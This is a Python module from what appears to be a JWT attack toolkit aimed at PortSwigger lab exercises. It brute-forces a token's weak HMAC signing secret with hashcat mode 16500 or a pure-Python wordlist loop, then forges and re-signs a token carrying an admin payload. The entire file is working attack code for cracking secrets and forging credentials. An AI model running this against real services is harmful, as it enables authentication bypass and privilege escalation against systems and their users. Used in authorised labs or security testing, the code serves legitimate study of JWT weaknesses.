"""C. Weak HMAC signing key (PortSwigger Lab 3).

Crack the HS256/384/512 secret against a wordlist, then re-sign an admin token
with the recovered secret. Uses hashcat (mode 16500) if available for speed,
else a pure-Python HMAC brute forcer.
"""
from __future__ import annotations

import hmac
import os
import shutil
import subprocess
import tempfile

from ..jwt_codec import JWT, sign
from .base import Attack, Candidate, Context

_DEFAULT_WORDLIST_NAME = "jwt.secrets.list"


def _find_wordlist(ctx: Context) -> str | None:
    if ctx.wordlist and os.path.exists(ctx.wordlist):
        return ctx.wordlist
    here = os.path.dirname(os.path.dirname(os.path.dirname(__file__)))
    cand = os.path.join(here, "wordlists", _DEFAULT_WORDLIST_NAME)
    return cand if os.path.exists(cand) else None


def _crack_hashcat(token: str, wordlist: str, ctx: Context) -> str | None:
    hc = shutil.which("hashcat")
    if not hc:
        return None
    with tempfile.TemporaryDirectory() as d:
        hashfile = os.path.join(d, "jwt.hash")
        potfile = os.path.join(d, "jwt.pot")
        with open(hashfile, "w") as f:
            f.write(token.strip())
        ctx.say("[weak-secret] running hashcat mode 16500 ...")
        subprocess.run(
            [hc, "-a", "0", "-m", "16500", hashfile, wordlist,
             "--potfile-path", potfile, "--quiet"],
            capture_output=True, text=True,
        )
        show = subprocess.run(
            [hc, "-m", "16500", hashfile, "--show", "--potfile-path", potfile, "--quiet"],
            capture_output=True, text=True,
        )
        # format: <token>:<secret>
        for line in show.stdout.splitlines():
            if ":" in line:
                return line.rsplit(":", 1)[1]
    return None


def _crack_python(jwt: JWT, wordlist: str, ctx: Context) -> str | None:
    signing_input = jwt.signing_input()
    target = jwt.signature
    alg = jwt.alg
    tried = 0
    with open(wordlist, "rb") as f:
        for raw in f:
            secret = raw.strip()
            if not secret:
                continue
            tried += 1
            if tried % 20000 == 0:
                ctx.say(f"[weak-secret] tried {tried} candidates ...")
            if hmac.compare_digest(sign(signing_input, alg, secret), target):
                return secret.decode("utf-8", "replace")
    return None


class WeakSecret(Attack):
    name = "weak-secret"
    description = "Crack a weak HMAC secret, then re-sign as admin."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return jwt.alg.upper().startswith("HS")

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        wl = _find_wordlist(ctx)
        if not wl:
            ctx.say("[weak-secret] no wordlist found (put jwt.secrets.list in wordlists/)")
            return []
        secret = _crack_hashcat(jwt.raw or jwt.serialize(), wl, ctx)
        if not secret:
            secret = _crack_python(jwt, wl, ctx)
        if not secret:
            ctx.say("[weak-secret] secret not in wordlist")
            return []
        ctx.say(f"[weak-secret] recovered secret: {secret!r}")
        forged = JWT(header=dict(jwt.header), payload=self._payload(jwt, ctx))
        token = forged.resign(alg=jwt.alg, key=secret.encode())
        return [Candidate(token=token, attack=self.name, note=f"secret={secret!r}")]
